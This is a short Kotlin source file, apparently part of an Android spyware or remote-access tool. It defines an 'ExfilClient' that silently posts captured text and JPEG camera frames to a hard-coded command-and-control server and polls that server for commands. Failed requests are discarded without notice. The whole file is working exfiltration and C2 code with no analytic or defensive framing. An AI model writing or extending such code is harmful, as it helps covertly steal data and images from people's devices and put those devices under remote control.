package com.ujicoba

import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject

object ExfilClient {
    private val client = OkHttpClient()
    private const val C2_BASE = "http://192.168.1.3:8080"

    fun send(data: String) {
        val body = data.toRequestBody("text/plain".toMediaType())
        val req = Request.Builder().url("$C2_BASE/log").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    fun sendFrame(jpeg: ByteArray) {
        val body = jpeg.toRequestBody("image/jpeg".toMediaType())
        val req = Request.Builder().url("$C2_BASE/frame").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    fun pollCommand(callback: (String?) -> Unit) {
        val req = Request.Builder().url("$C2_BASE/cmd").get().build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) { callback(null) }
            override fun onResponse(call: Call, response: Response) {
                response.use {
                    val body = it.body?.string() ?: "{}"
                    val cmd = try {
                        JSONObject(body).optString("cmd").ifBlank { null }
                    } catch (e: Exception) { null }
                    callback(cmd)
                }
            }
        })
    }
}
